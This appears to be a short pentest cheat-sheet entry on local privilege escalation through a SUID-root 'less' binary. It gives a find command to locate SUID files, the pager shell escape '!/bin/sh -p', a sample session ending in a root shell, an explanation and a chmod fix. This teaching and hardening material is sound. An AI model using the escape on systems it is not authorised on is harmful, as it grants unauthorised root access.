# SUID PrivEsc: less

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep less
```

Expected output:

```text
/usr/bin/less
```

# 2. Exploitation
the exploit/abuse command:

```bash
less /etc/passwd
```

Inside the pager, type:

```text
!/bin/sh -p
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ less /etc/passwd      <-- pager opens

!/bin/sh -p             <-- shell escape

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command chain: less /etc/passwd → !/bin/sh -p

+ less -> Pager runs with SUID root privileges (EUID=0).

+ !/bin/sh -p -> ! in less executes a shell command. Because less is running as root, the spawned shell inherits root privileges; -p keeps EUID=0.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/less
```
